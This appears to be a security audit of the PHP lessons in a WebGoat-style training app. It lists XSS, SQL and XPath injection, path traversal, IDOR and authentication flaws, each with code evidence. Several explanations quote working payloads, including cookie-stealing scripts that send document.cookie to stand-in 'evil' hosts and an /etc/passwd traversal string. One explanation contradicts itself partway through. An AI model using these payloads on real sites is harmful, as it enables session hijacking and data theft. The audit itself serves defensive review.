
## challenges/single/AccessControlMatrix/index.php

### [HIGH] Reflected XSS via unescaped user input in HTML output
- **File**: `challenges/single/AccessControlMatrix/index.php:73-74`
- **CWE**: CWE-79
- **Evidence**:
```php
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
...
$this->htmlContent .= $string;
```
- **Explanation**: `$_POST['user']` and `$_POST['resource']` are interpolated directly into HTML and appended to the lesson's page content without any output encoding (`htmlspecialchars`/`htmlentities`). An attacker can submit `user` or `resource` containing e.g. `<script>document.location='//evil/?c='+document.cookie</script>` (or an `<img onerror=...>` payload) and have arbitrary JavaScript execute in the browser of anyone viewing the response, enabling session hijacking/defacement. Note `$userRoleTitle` is also attacker-influenced indirectly, but the direct POST values are the clear injection point.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Missing server-side authorization on Delete action (business-layer access control bypass)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91-105`
- **CWE**: CWE-862
- **Evidence**:
```
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {

        $loggedInUserRole = $this->getRole($loggedUser);
        if ($loggedInUserRole == "employee") {
            $this->setCompleted(true);
        }

        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The "Delete" button is only rendered for admins, but the server-side handler never verifies the caller's role before deleting. Any authenticated user (e.g., an employee) can submit a POST with `action=Delete` and an arbitrary `user` id, and the target account is deleted. The role is fetched only to mark the lesson complete, not to enforce the check — the authorization decision is made solely by the client-side UI.

### [HIGH] IDOR: any authenticated user can view any user's sensitive data (salary, credit card)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87-89, 202-244`
- **CWE**: CWE-639
- **Evidence**:
```
} elseif ($_POST['action'] == "View") {
    $this->showScreen3();
    return true;
...
$userDetails = $this->getUsers($_POST['user']);
```
- **Explanation**: `showScreen3()` displays the record for whatever `user` id is posted, with no check that the id belongs to the logged-in user or that the caller's role permits viewing it. An employee can POST `action=View&user=<any id>` and retrieve other users' salary, credit card number, and card limit, which are rendered directly into the HTML.

### [MEDIUM] Passwords stored and compared in plaintext
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:265`
- **CWE**: CWE-256
- **Evidence**:
```
$userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
```
- **Explanation**: Passwords are stored in cleartext in the database (see the `reset()` seed data, e.g. `'larry'`, `'john'`) and compared directly. A database leak or read-primitive exposes all credentials; no hashing (bcrypt/argon2) is used.

### [LOW] Reflected/stored values rendered into HTML without escaping
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:129, 161, 181, 207-243`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "<option value='$user[id]'>$user[first_name] $user[last_name] ($user[role])</option>";
```
- **Explanation**: User-controlled fields (`first_name`, `last_name`, etc.) are interpolated into HTML without `htmlspecialchars`. If an attacker can influence stored values (e.g., via registration or another lesson vector), this leads to stored XSS. Severity is low here because the shown write paths are limited.

## challenges/single/FailOpenAuthentication/index.php

### [HIGH] Fail-open authentication on exception
- **File**: `challenges/single/FailOpenAuthentication/index.php:87-91`
- **CWE**: CWE-288
- **Evidence**:
```
                } catch (\Exception $e) {
                    // Because of the exception session
                    // is not deleted and Login in successful
                    $this->setCompleted(true);
                }
```
- **Explanation**: If an exception is thrown during credential comparison (e.g., by omitting the `password` parameter entirely, causing an undefined-index error, or supplying arrays as parameters), the catch block runs *without* deleting the session data saved at line 76. Since `$_POST['username']` was already stored in the session before the check, the user is treated as logged in and granted access without valid credentials. An attacker bypasses authentication by forcing an error in the comparison logic.

### [MEDIUM] Reflected XSS via stored session username
- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79
- **Evidence**:
```
        $this->htmlContent .= "<h4>Welcome $username.</h4><br>
```
- **Explanation**: `$username` comes directly from `$_POST['username']` (line 76) and is interpolated into HTML without escaping. An attacker submits a username such as `<script>alert(1)</script>`; it is stored in the session and rendered unescaped in the welcome message, executing arbitrary JavaScript in the victim's browser (session hijacking, defacement).

## challenges/single/ForcedBrowsing/index.php

_No vulnerabilities found._

This file is an intentionally vulnerable training lesson (WebGoat "Forced Browsing"); the unprotected `/conf` route is the deliberate lesson objective, not an accidental security weakness in production code.

## challenges/single/ForgotPassword/index.php

### [MEDIUM] Reflected XSS via unsanitized POST username
- **File**: `challenges/single/ForgotPassword/index.php:81`
- **CWE**: CWE-79
- **Evidence**:
```
$message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
$this->htmlContent .= $message;
```
- **Explanation**: The `username` POST parameter is interpolated directly into HTML without `htmlspecialchars()` or any output encoding. An attacker can submit a form (e.g., via a crafted auto-submitting page or direct POST request) with `username` set to `<img src=x onerror=alert(document.cookie)>`, and the payload is rendered in the victim's browser when the response is displayed, allowing session hijacking or defacement. Note the payload renders even when the username/color combination is wrong? No — it only renders on success, but an attacker who knows the answers (admin/green, trivially guessable per the hints) can trigger it; also the same unsanitized value is compared but never encoded anywhere.

## challenges/single/HTTPOnly/index.php

### [LOW] Session cookie set without HttpOnly flag
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The `unique2u` cookie, which represents a session token, is set with the HttpOnly flag explicitly disabled (`false` as the last argument). Any XSS vulnerability on the site would allow JavaScript to read the cookie via `document.cookie` and exfiltrate the session token, enabling session hijacking. Note: this appears to be an intentionally vulnerable training lesson (WebGoat) demonstrating the HttpOnly concept, so the weakness is by design; in a real application this would be a direct session-hijacking enabler.

## challenges/single/HiddenFields/index.php

### [HIGH] Price tampering via client-controlled hidden field
- **File**: `challenges/single/HiddenFields/index.php:65`
- **CWE**: CWE-472 (External Control of Assumed-Immutable Web Parameter) / CWE-807
- **Evidence**:
```
$amountCharged = $_POST['quantity'] * $_POST['price'];
...
if ($_POST['price'] < 3000) {
    $this->setCompleted(true);
}
```
- **Explanation**: The unit price is supplied by the client (transmitted in a hidden form field) and trusted by the server to compute the charge. An attacker intercepts the request and sets `price` to an arbitrary value (e.g., `1`), so the "amount charged from your Credit Card" is attacker-controlled — a classic e-commerce price-tampering flaw allowing purchases at any price. The server should store prices server-side and only accept quantity from the client.

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected XSS via unescaped user input
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```
$userName = urldecode($_POST['username']);
...
$this->htmlContent .= " $userName";
```
- **Explanation**: The `username` POST parameter is URL-decoded and echoed directly into the HTML page without any escaping (`htmlspecialchars`). An attacker can submit e.g. `username=<script>document.location='//evil.com/?c='+document.cookie</script>` (or a crafted link auto-submitting the form) to execute arbitrary JavaScript in the context of the application, enabling session hijacking, defacement, or phishing. The `str_replace("\n", "<br>", ...)` on line 71 further confirms the value is treated as raw HTML.

## challenges/single/NumericSQLInjection/index.php

### [HIGH] SQL Injection via concatenated POST parameter
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
called with attacker-controlled input at line 106:
```
$queryResults = $this->getWeatherInfo($_POST['station']);
```
- **Explanation**: `$_POST['station']` is concatenated directly into the SQL query without parameterization or validation. An attacker can submit e.g. `101 OR 1=1` (or UNION-based payloads) to dump arbitrary data from the database, bypass the lesson's intended logic, or in MySQL stacked-query-capable drivers modify/exfiltrate data. Impact: full read access to database contents reachable by the application's DB user.

### [MEDIUM] Reflected XSS in query echo
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "<div class='alert alert-warning'>
    SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The raw `$_POST['station']` value is echoed into HTML without escaping. An attacker can craft a POST (e.g., via auto-submitting form cross-site) with `station` containing `<script>...</script>` to execute JavaScript in a victim's browser session (session hijacking/defacement).

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Path traversal — arbitrary file read via unsanitized POST parameter
- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```php
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    // Add pre tags so that file is displayed in actual format
    $this->htmlContent .= "$fileName<pre>";
    $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The `file` POST parameter is concatenated directly onto the allowed directory with no validation or `realpath()`/`basename()` check. An attacker submits `file=../../../../etc/passwd` (or a Windows equivalent) and the file's full contents are read and rendered in the page, disclosing arbitrary files readable by the web server user (config files, credentials, source code). The `strpos($fileName, "/")` check is only used to mark the lesson complete, not to block traversal.

### [MEDIUM] Reflected XSS via unsanitized file name echoed into HTML
- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "$fileName<pre>";
```
- **Explanation**: The attacker-controlled `$_POST['file']` value is echoed into the HTML response without `htmlspecialchars()` (the `<option>` values at line 77 are also unescaped). A crafted POST (e.g., via a cross-site auto-submitting form, since the form has no CSRF protection) with `file=<script>document.location='//evil/?c='+document.cookie</script>` executes JavaScript in the victim's browser session.

## challenges/single/SessionFixation/index.php

### [HIGH] Reflected/Stored XSS via unsanitized email content echoed into HTML
- **File**: `challenges/single/SessionFixation/index.php:148`
- **CWE**: CWE-79
- **Evidence**:
```php
private function showStage2($emailContent)
{
    $this->htmlContent .= file_get_contents(__DIR__."/stage2.html");
    $this->htmlContent .= $emailContent;
}
```
- **Explanation**: In Stage 1, arbitrary user-supplied `$_POST['content']` is stored in the session (line 79) after only a weak check that the string contains `?SID=`. In Stage 2, `showStage2()` concatenates this content directly into `$this->htmlContent` without any HTML encoding. An attacker can submit content such as `<script>document.location='?SID=x&c='+document.cookie</script>?SID=x` (or any HTML/JS containing `?SID=`), which is then rendered raw in the victim's browser, enabling script injection, cookie theft, and session hijacking. The content should be escaped with `htmlspecialchars()` before output.

### [LOW] Hardcoded credentials
- **File**: `challenges/single/SessionFixation/index.php:34-35`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "Jane";
const PASSWORD = "tarzan";
```
- **Explanation**: Login credentials are hardcoded in source. In this training-app context the impact is limited (the credentials are even revealed in the hints), but hardcoded secrets are a bad practice and would be a real issue if reused in production code.

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Weak authentication cookie using trivially reversible encoding
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:131-138`
- **CWE**: CWE-327
- **Evidence**:
```
private function encode($string)
{
    for ($i = 0; $i < strlen($string); $i++) {
        $string[$i] = chr(ord($string[$i]) + 1);
    }

    return strrev($string);
}
```
- **Explanation**: The authentication cookie is just the username concatenated with a hardcoded salt (`SALT = "12345"`, line 35), then "encoded" with a Caesar shift of +1 and a string reversal. This is fully reversible by anyone, and the salt is in the source. An attacker who knows a valid username (e.g. `alice`) can compute the cookie value offline (`encode("alice12345")`) without ever logging in, gaining full authentication as that user. Line 95-98 even grants lesson completion purely on presenting this forged cookie. Session tokens must be cryptographically random server-side values (or HMAC-signed with a secret key), not derivable from public information.

### [MEDIUM] Hardcoded credentials and secret salt
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:32-35`
- **CWE**: CWE-798
- **Evidence**:
```
const USERNAME1 = "webgoat";
const USERNAME2 = "owasp";
const USERNAME3 = "alice";
const SALT = "12345";
```
- **Explanation**: Valid usernames, passwords (identical to usernames, lines 71/74), and the cookie salt are hardcoded constants in the source. Anyone with access to the code (or the published repository) obtains valid credentials and the cookie-forgery secret, defeating both authentication and cookie integrity.

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath injection via unsanitized POST parameters
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: `$_POST['username']` and `$_POST['pass']` are interpolated directly into the XPath query without escaping or parameterization. An attacker can submit `username = ' or 'a'='a` (or `' or 1=1 or '`) to break out of the predicate and match all employees, bypassing authentication and dumping every user's `loginID`, `accountno`, and `salary` into the rendered page. Boolean-based blind extraction of arbitrary XML data is also possible. Impact: authentication bypass and full disclosure of the employee records stored in `employees.xml`.

## challenges/single/XSS1/index.php

### [HIGH] Reflected XSS via unsanitized PIN in error message
- **File**: `challenges/single/XSS1/index.php:71-72`
- **CWE**: CWE-79
- **Evidence**:
```
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
```
- **Explanation**: The user-supplied `$_POST['pin']` is interpolated directly into HTML without `htmlspecialchars()` or any output encoding. An attacker submits `pin=<script>document.location='http://evil/?c='+document.cookie</script>` (or `<img src=x onerror=...>`) and the injected script executes in the victim's browser when the error page renders, enabling cookie theft, session hijacking, and defacement. Note: this is an intentionally vulnerable training lesson (WebGoat), but the flaw is real and exploitable as shown.

## challenges/single/XSS2/index.php

### [HIGH] Stored XSS via unescaped message output
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "<li>$message[message]</li>";
```
- **Explanation**: User-supplied `$_POST['message']` (line 65) is stored in the database without sanitization and later echoed directly into the HTML page without `htmlspecialchars()` or any output encoding. An attacker submits a message such as `<script>document.location='http://evil/?c='+document.cookie</script>`, which is persisted and then executes in the browser of every user who views the lesson page (session hijacking, credential theft, defacement). This is a classic stored XSS: the payload persists in the DB and fires on each page load until messages are deleted.

## challenges/single/XSS3/index.php

### [HIGH] Reflected XSS via unescaped user-supplied message
- **File**: `challenges/single/XSS3/index.php:62`
- **CWE**: CWE-79
- **Evidence**:
```
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
- **Explanation**: The user-controlled `$_POST['message']` is passed to `addMessage()` without any HTML encoding or sanitization. If `addMessage()` renders the message into the lesson's HTML output (as implied by `$this->htmlContent`), an attacker can inject arbitrary JavaScript (e.g., `<script>document.location='//evil.com/?c='+document.cookie</script>`), which executes in the browser of any user viewing the page, enabling cookie theft/session hijacking. Even though this is an intentionally vulnerable training lesson, the code as written is a genuine reflected XSS sink. It should use `htmlspecialchars($_POST['message'], ENT_QUOTES, 'UTF-8')` before output.
